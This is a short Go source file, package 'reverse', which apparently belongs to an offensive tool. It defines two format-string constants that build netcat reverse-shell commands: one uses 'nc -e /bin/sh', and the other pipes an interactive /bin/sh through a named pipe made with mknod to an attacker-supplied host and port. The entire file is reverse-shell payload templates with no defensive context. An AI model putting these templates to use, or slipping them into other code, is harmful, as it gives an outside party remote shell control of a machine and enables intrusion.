package reverse
const NetcatGaping = `nc %s %d -e /bin/sh`
const NetcatMknod = `cd /tmp/; mknod %s p;cat %s|/bin/sh -i 2>&1|nc %s %d >%s; rm %s;`
